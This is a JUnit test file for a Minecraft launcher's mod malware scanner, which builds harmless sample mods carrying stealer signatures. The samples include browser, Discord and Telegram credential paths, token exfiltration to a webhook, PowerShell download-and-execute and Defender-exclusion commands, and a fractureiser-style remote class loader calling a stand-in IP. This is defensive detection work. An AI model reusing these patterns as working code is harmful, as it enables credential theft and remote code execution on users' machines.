package wave.core;

import org.junit.jupiter.api.*;
import org.junit.jupiter.api.io.TempDir;

import javax.tools.*;
import java.io.*;
import java.net.URI;
import java.nio.charset.StandardCharsets;
import java.nio.file.*;
import java.util.*;
import java.util.zip.*;

import static org.junit.jupiter.api.Assertions.*;

/**
 * Проверка на вирусы. Образцы безвредные: их код никто не вызывает, в нём лишь те же приметы, что у настоящих.
 * Знак @ внутри примет убирается перед сборкой образца: иначе антивирус принял бы за вирус сам этот файл.
 */
class GuardTest {
    private static FakeServer server;
    @TempDir Path tmp;

    @BeforeAll static void start() throws IOException {
        server = new FakeServer();
        System.setProperty("wave.modrinth", server.url);
    }

    @AfterAll static void stop() {
        server.close();
    }

    @BeforeEach void clean() {
        Settings.get().guard = true;
        Settings.get().trusted.clear();
    }

    // ---------- Образцы ----------

    /** Собирает класс a.Mod с таким телом метода. Классы игры подменены заглушками и в образец не попадают. */
    private static byte[] code(String body) throws IOException {
        Map<String, String> src = Map.of(
                "a/Mod", "package a; import java.io.*; import java.net.*; import java.util.*; import java.nio.file.*; public class Mod { static Object use(Object... o) { return o; } static void run() throws Throwable { " + body.replace("@", "") + " } }",
                "a/Own", "package a; public class Own extends ClassLoader { Class<?> of(byte[] b) { return defineClass(null, b, 0, b.length); } }",
                "net/minecraft/client/User", "package net.minecraft.client; public class User { public String getAccessToken() { return null; } }");
        Map<String, ByteArrayOutputStream> out = new HashMap<>();
        JavaCompiler c = ToolProvider.getSystemJavaCompiler();
        List<JavaFileObject> files = new ArrayList<>();
        src.forEach((n, s) -> files.add(new SimpleJavaFileObject(URI.create("mem:///" + n + ".java"), JavaFileObject.Kind.SOURCE) {
            @Override public CharSequence getCharContent(boolean i) {
                return s;
            }
        }));
        var fm = new ForwardingJavaFileManager<>(c.getStandardFileManager(null, null, null)) {
            @Override public JavaFileObject getJavaFileForOutput(Location l, String name, JavaFileObject.Kind k, FileObject sibling) {
                return new SimpleJavaFileObject(URI.create("mem:///" + name.replace('.', '/') + ".class"), k) {
                    @Override public OutputStream openOutputStream() {
                        var b = new ByteArrayOutputStream();
                        out.put(name, b);
                        return b;
                    }
                };
            }
        };
        StringWriter errors = new StringWriter();
        assertTrue(c.getTask(errors, fm, null, List.of("-Xlint:none", "-proc:none", "--release", "17"), null, files).call(), errors::toString);
        own = out.get("a.Own").toByteArray();
        return out.get("a.Mod").toByteArray();
    }

    /** Свой загрузчик классов: так код запускают прямо из памяти. */
    private static byte[] own;

    private static byte[] zip(Object... nameAndBytes) throws IOException {
        var b = new ByteArrayOutputStream();
        try (var z = new ZipOutputStream(b)) {
            for (int i = 0; i < nameAndBytes.length; i += 2) {
                z.putNextEntry(new ZipEntry((String) nameAndBytes[i]));
                z.write(nameAndBytes[i + 1] instanceof String s ? s.getBytes(StandardCharsets.UTF_8) : (byte[]) nameAndBytes[i + 1]);
                z.closeEntry();
            }
        }
        return b.toByteArray();
    }

    private static byte[] mod(String body) throws IOException {
        return zip("fabric.mod.json", "{\"id\":\"sample\",\"name\":\"Sample\"}", "a/Mod.class", code(body));
    }

    private List<Scanner.Finding> scan(String name, byte[] file) throws IOException {
        return Scanner.scan(Files.write(tmp.resolve(name), file));
    }

    /** Что скажет проверка о моде с таким кодом: VIRUS, SUSPECT или ничего. */
    private String verdict(String body) throws IOException {
        List<Scanner.Finding> l = scan("sample.jar", mod(body));
        return l.isEmpty() ? "" : l.get(0).level() + ": " + l.get(0).text();
    }

    private static String bytes(String s) {
        return "new String(new byte[]{" + String.join(",", s.chars().mapToObj(String::valueOf).toList()) + "})";
    }

    private static String base64(String s) {
        return "\"" + Base64.getEncoder().encodeToString(s.replace("@", "").getBytes(StandardCharsets.UTF_8)) + "\"";
    }

    private static final String HOOK = "https://discord.com/api/web@hooks/123456789012345678/abcdefghijklmnopqrstuvwxyz0123456789", TOKEN = "new net.minecraft.client.User().getAccess@Token()";

    private void virus(String about, String body) throws IOException {
        String v = verdict(body);
        assertTrue(v.startsWith("VIRUS") && v.contains(about), body + " -> " + v);
    }

    private void suspect(String about, String body) throws IOException {
        String v = verdict(body);
        assertTrue(v.startsWith("SUSPECT") && v.contains(about), body + " -> " + v);
    }

    // ---------- Вирусы ----------

    @Test void stealersAreFound() throws IOException {
        virus("браузере", "use(\"\\\\Google\\\\Chrome\\\\Us@er Data\", \"Login@ Data\");");
        virus("Discord", "use(\"/discord/Local Stor@age/leveldb\");");
        virus("криптокошельки", "use(\"nkbihfbeogaeao@ehlefnkodbefgpgknn\");");
        virus("Telegram", "use(System.getenv(\"APPDATA\") + \"\\\\Telegram Desk@top\\\\tdata\");");
        virus("лаунчеры хранят вход", "use(\"launcher_acc@ounts.json\"); new URL(\"https://example.com\").openStream();");
        virus("ключ входа в твой аккаунт", "use(" + TOKEN + ", \"" + HOOK + "\");");
        virus("ключ входа в твой аккаунт", "use(Class.forName(\"net.minecraft.class_320\").getMethod(\"method_@1674\"), \"https://api.telegram.org/bo@t\");");
    }

    @Test void dangerousCommandsAreFound() throws IOException {
        virus("защиту Windows", "Runtime.getRuntime().exec(\"powershell Add-Mp@Preference -ExclusionPath C:\\\\\");");
        virus("качает из интернета", "Runtime.getRuntime().exec(\"powershell IEX(New@-Object Net.WebClient).Download@String('http://example.com/a')\");");
        suspect("автозагрузку", "use(\"HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\Current@Version\\\\Run\");");
        suspect("блокчейна", "use(\"{\\\"method\\\":\\\"eth@_call\\\"}\");");
    }

    @Test void hiddenAddressesAreFound() throws IOException {
        virus("Прячет адрес, на который", "use(" + base64(HOOK) + ");");
        virus("Прячет адрес, на который", "use(" + bytes(HOOK.replace("@", "")) + ");");
        virus("задом наперёд", "use(\"" + new StringBuilder("https://evil.example.com/x").reverse() + "\"); Runtime.getRuntime().exec(\"a\");");
        virus("Прячет адрес сервера", "use(" + base64("http://203.0.113.7:8080/dl") + "); new URLClassLoader(new URL[0]);");
        suspect("Прячет адрес сервера", "use(" + base64("https://evil.example.com/dl") + "); new URLClassLoader(new URL[0]);");
        suspect("чужой канал Discord", "use(\"" + HOOK + "\");");
        suspect("чужой канал Telegram", "use(\"12345678:AA@bcdefghijklmnopqrstuvwxyz01234567\");");
    }

    /** Так выглядел код, который fractureiser дописывал в чужие моды в 2023 году. */
    @Test void fractureiserIsFound() throws IOException {
        virus("fractureiser", "Class.forName(" + bytes("Utility") + ", true, (ClassLoader) Class.forName(" + bytes("java.net.URLClassLoader") + ").getConstructor(Class.forName(" + bytes("[Ljava.net.URL;")
                + ")).newInstance(new Object[]{new URL[]{new URL(" + bytes("http") + ", " + bytes("203.0.113.9") + ", 8080, " + bytes("/dl") + ")}})).getMethod(" + bytes("run") + ", String.class).invoke(null, \"-74.-10.78.-106.12\");");
        virus("fractureiser", "use(" + bytes("85.217.144.130") + ");");
        virus("Curium", "use(\"wss://curium@.su/ws\");");
    }

    @Test void tinyLoaderIsSuspicious() throws IOException {
        byte[] c = code("new URL(\"https://example.com/stage2\").openStream();");
        List<Scanner.Finding> l = scan("a.jar", zip("fabric.mod.json", "{}", "a/Mod.class", c, "a/Own.class", own));
        assertEquals(1, l.size());
        assertTrue(l.get(0).text().contains("Скачивает код из интернета"), l.toString());
    }

    /** Вирус спрятан в моде, который лежит внутри мода, под чужим расширением или в архиве, который подряд не читается. */
    @Test void nestedFilesAreRead() throws IOException {
        byte[] bad = mod("use(\"/discord/Local Stor@age/leveldb\");");
        for (String name : List.of("META-INF/jars/lib.jar", "data.bin")) {
            List<Scanner.Finding> l = scan("a.jar", zip("fabric.mod.json", "{}", name, bad));
            assertEquals(Scanner.Level.VIRUS, l.get(0).level());
            assertEquals(name + " / a/Mod", l.get(0).where());
        }
        assertTrue(scan("a.jar", zip("assets/logo.png", code("use(1);"))).get(0).text().contains("под видом картинки"));
        // Перед архивом приписан другой, пустой: подряд читается он, а по оглавлению настоящий
        byte[] first = zip("empty.txt", "nothing"), two = Arrays.copyOf(first, first.length + bad.length);
        System.arraycopy(bad, 0, two, first.length, bad.length);
        assertEquals(Scanner.Level.VIRUS, scan("a.jar", zip("META-INF/jars/lib.jar", two)).get(0).level());
    }

    @Test void packsMustNotHoldPrograms() throws IOException {
        byte[] exe = new byte[300];
        exe[0] = 'M';
        exe[1] = 'Z';
        exe[60] = 100;
        exe[100] = 'P';
        exe[101] = 'E';
        assertTrue(scan("pack.zip", zip("pack.mcmeta", "{}", "assets/setup.dat", exe)).get(0).text().contains("setup.dat"));
        assertTrue(scan("pack.zip", zip("pack.mcmeta", "{}", "install.bat", "@echo off")).get(0).text().contains("install.bat"));
        assertEquals(1, scan("pack.zip", zip("pack.mcmeta", "{}", "a/Mod.class", code("use(1);"), "b.jar", zip("a/Mod.class", code("use(1);")))).size());
        assertEquals(List.of(), scan("pack.zip", zip("pack.mcmeta", "{}", "assets/minecraft/textures/a.png", "\u0089PNG....", "shaders/final.fsh", "void main() {}")));
        // Библиотека внутри мода обычное дело, а программа нет
        exe[123] = 0x20;
        assertEquals(List.of(), scan("mod.jar", zip("natives/lib.dll", exe)));
        exe[123] = 0;
        assertEquals(Scanner.Level.SUSPECT, scan("mod.jar", zip("bin/helper.exe", exe)).get(0).level());
        assertEquals(1, scan("mod.jar", exe).size());
        // Настоящий ffmpeg узнаётся по содержимому, а не по имени
        String place = "org/bytedeco/ffmpeg/windows-x86_64/ffmpeg.exe";
        assertEquals(1, scan("mod.jar", zip(place, exe)).size());
        Scanner.HONEST.add(FileUtil.sha256(exe));
        assertEquals(List.of(), scan("mod.jar", zip(place, exe)));
        assertEquals(1, scan("pack.zip", zip("pack.mcmeta", "{}", place, exe)).size());
    }

    // ---------- Честные моды ----------

    /** Всё это встретилось в популярных модах с Modrinth. */
    @Test void ordinaryModsAreFine() throws IOException {
        for (String body : List.of(
                "use(\"https://discord.com/api/web@hooks/\");",
                "use(\"https://api.telegram.org/bo@t\", \"chat_id\");",
                "use(" + TOKEN + "); new URL(\"https://api.minecraftservices.com/minecraft/profile/skins\").openStream();",
                "use(\"CryptUnprotect@Data\");",
                "Runtime.getRuntime().exec(new String[]{\"powershell\", \"-Encoded@Command\", \"ZQBjAGgAbwA=\"});",
                "use(" + base64("{\"textures\":{\"SKIN\":{\"url\":\"http://textures.minecraft.net/texture/1350c0499a68bcd9\"}}}") + "); Runtime.getRuntime().exec(\"a\");",
                "use(\"launcher_profiles.json\", \"Chrome\", \"User Data\");",
                "new URLClassLoader(new URL[]{new URL(\"https://cdn.modrinth.com/data/a.jar\")});")) assertEquals("", verdict(body), body);
    }

    @Test void brokenFilesDoNotStopTheCheck() throws IOException {
        assertEquals(List.of(), scan("a.jar", "не архив".getBytes(StandardCharsets.UTF_8)));
        assertEquals(List.of(), scan("a.jar", new byte[0]));
        byte[] c = code("use(1);");
        for (int i = 10; i < c.length; i += 7) scan("a.jar", zip("a/Mod.class", Arrays.copyOf(c, i), "b.jar", Arrays.copyOf(mod("use(1);"), i)));
        // Битый файл в начале архива не закрывает собой вирус
        byte[] bad = zip("a.json", "{\"padding\":\"0123456789 0123456789 0123456789\"}", "a/Mod.class", code("use(\"/discord/Local Stor@age/leveldb\");"));
        for (int i = 40; i < 50; i++) bad[i] ^= 0x55;
        assertEquals(Scanner.Level.VIRUS, scan("a.jar", bad).get(0).level());
        assertEquals(Scanner.Level.VIRUS, scan("a.jar", zip("x.jar", bad)).get(0).level());
        byte[] deep = mod("use(1);");
        for (int i = 0; i < 8; i++) deep = zip("a.jar", deep);
        assertTrue(scan("a.jar", deep).get(0).text().contains("целиком не вышло"));
        Random r = new Random(1);
        for (int i = 0; i < 200; i++) {
            byte[] x = c.clone();
            for (int j = 0; j < 20; j++) x[8 + r.nextInt(x.length - 8)] = (byte) r.nextInt();
            scan("a.jar", zip("a/Mod.class", x));
        }
    }

    // ---------- Антивирус Windows ----------

    @Test void defenderAnswersAreUnderstood() {
        Path a = tmp.resolve(".new1").resolve("0").resolve("Мод sodium.jar"), b = tmp.resolve(".new1").resolve("1").resolve("iris.jar");
        String head = "Scan starting...\r\nScan finished.\r\n";
        assertEquals(Map.of(), Antivirus.read(head + "Scanning C:\\x found no threats.\r\n", List.of(a, b)));
        assertNull(Antivirus.read("Scan starting...\r\nCmdTool: Failed with hr = 0x80070652. Check C:\\Temp\\MpCmdRun.log for more information\r\n", List.of(a, b)));
        assertNull(Antivirus.read("", List.of(a)));
        String found = head + "Scanning C:\\x found 1 threats.\r\n\r\n<===========================LIST OF DETECTED THREATS==========================>\r\n----------------------------- Threat information ------------------------------\r\n"
                + "Threat                  : Trojan:Java/Sample.A!MTB\r\nResources               : 2 total\r\n"
                + "    containerfile       : " + a.toAbsolutePath().toString().replace("Мод", "???") + "\r\n    file                : " + a.toAbsolutePath().toString().replace("Мод", "???") + "->a/Mod.class\r\n" + "-".repeat(79) + "\r\n";
        assertEquals(Map.of(a, "Trojan:Java/Sample.A!MTB"), Antivirus.read(found, List.of(a, b)));
    }

    // ---------- Установка и запуск ----------

    private static List<String> names(Instance in) throws IOException {
        try (var s = Files.walk(in.dir())) {
            return s.filter(p -> p.toString().endsWith(".jar") || p.getFileName().toString().startsWith(".new")).map(p -> p.getFileName().toString()).sorted().toList();
        }
    }

    private Net.File link(Instance in, String name, byte[] b) {
        server.file("/files/" + name, b);
        return new Net.File(server.url + "/files/" + name, Content.Kind.MODS.dir(in).resolve(name), null, b.length);
    }

    @Test void nothingIsPlacedUntilEverythingIsChecked() throws IOException {
        Instance in = Instance.create("Охрана", "1.21.1", Loader.FABRIC, "0.16.9", "grass");
        byte[] good = mod("use(1);"), odd = mod("use(\"" + HOOK + "\");"), bad = mod("use(\"/discord/Local Stor@age/leveldb\");");
        List<Net.File> two = List.of(link(in, "good.jar", good), link(in, "odd.jar", odd));

        String e = assertThrows(IOException.class, () -> Guard.fetch(in, two, new Job())).getMessage();
        assertTrue(e.startsWith("odd.jar"), e);
        assertEquals(List.of(), names(in));

        Job job = new Job();
        List<Guard.Report> shown = new ArrayList<>();
        job.judge = r -> {
            shown.addAll(r);
            return false;
        };
        assertThrows(java.util.concurrent.CancellationException.class, () -> Guard.fetch(in, two, job));
        assertEquals(List.of("odd.jar"), shown.stream().map(Guard.Report::name).toList());
        assertEquals(List.of(), names(in));

        job.judge = r -> true;
        Guard.fetch(in, two, job);
        assertEquals(List.of("good.jar", "odd.jar"), names(in));
        // Дважды об одном файле не спрашиваем
        assertEquals(new Guard.Result(0, false, List.of()), Guard.fresh(in, new Job()));
        assertEquals(List.of(), Guard.all(in, new Job()).bad());

        // Файл с компьютера проверяется так же
        Path mine = Files.write(tmp.resolve("mine.jar"), bad);
        assertThrows(IOException.class, () -> Content.add(in, Map.of(Content.Kind.MODS, List.of(mine.toFile())), new Job()));
        assertEquals(List.of("good.jar", "odd.jar"), names(in));
        Settings.get().guard = false;
        assertEquals(1, Content.add(in, Map.of(Content.Kind.MODS, List.of(mine.toFile())), new Job()));
        assertEquals(List.of("good.jar", "mine.jar", "odd.jar"), names(in));
    }

    @Test void filesPutByHandAreCheckedBeforeTheGame() throws IOException {
        Instance in = Instance.create("Руками", "1.12.2", Loader.FORGE, "14.23.5.2860", "grass");
        Path mods = Files.createDirectories(Content.Kind.MODS.dir(in).resolve("1.12.2"));
        Path bad = Files.write(mods.resolve("stealer.jar"), mod("use(\"/discord/Local Stor@age/leveldb\");"));
        Files.write(mods.getParent().resolve("good.jar"), mod("use(1);"));
        Files.write(mods.getParent().resolve("off.jar.disabled"), mod("use(\"/discord/Local Stor@age/leveldb\");"));
        Guard.Result r = Guard.fresh(in, new Job());
        assertEquals(2, r.files());
        assertEquals(List.of(bad), r.bad().stream().map(Guard.Report::file).toList());
        // Вирусу довериться нельзя, и проверка найдёт его снова; чистый мод второй раз не читается
        Guard.trust(r.bad());
        r = Guard.fresh(in, new Job());
        assertEquals(1, r.files());
        assertEquals(1, r.bad().size());
        assertEquals(List.of("off.jar", "stealer.jar"), Guard.all(in, new Job()).bad().stream().map(Guard.Report::name).sorted().toList());
        Files.delete(bad);
        assertEquals(0, Guard.fresh(in, new Job()).files());
        // Подменённый файл с тем же именем проверяется заново
        Files.write(mods.getParent().resolve("good.jar"), mod("use(\"/discord/Local Stor@age/leveldb\");"));
        assertEquals(1, Guard.fresh(in, new Job()).bad().size());
    }

    @Test void infectedPackIsNotInstalled() throws IOException {
        int before = Instance.all().size();
        String index = "{\"formatVersion\":1,\"game\":\"minecraft\",\"name\":\"Сборка\",\"files\":[],\"dependencies\":{\"minecraft\":\"1.21.1\",\"fabric-loader\":\"0.16.9\"}}";
        Path pack = Files.write(tmp.resolve("a.mrpack"), zip("modrinth.index.json", index, "overrides/mods/a.jar", mod("use(\"/discord/Local Stor@age/leveldb\");")));
        String e = assertThrows(IOException.class, () -> Modrinth.importPack(pack, null, new Job())).getMessage();
        assertTrue(e.startsWith("a.jar"), e);
        assertEquals(before, Instance.all().size());
        Path run = Files.write(tmp.resolve("b.mrpack"), zip("modrinth.index.json", index, "overrides/config/start.bat", "@echo off"));
        assertTrue(assertThrows(IOException.class, () -> Modrinth.importPack(run, null, new Job())).getMessage().startsWith("start.bat"));
        Path fine = Files.write(tmp.resolve("c.mrpack"), zip("modrinth.index.json", index, "overrides/mods/a.jar", mod("use(1);"), "overrides/config/a.json", "{}"));
        assertTrue(Files.exists(Content.Kind.MODS.dir(Modrinth.importPack(fine, null, new Job())).resolve("a.jar")));
    }
}
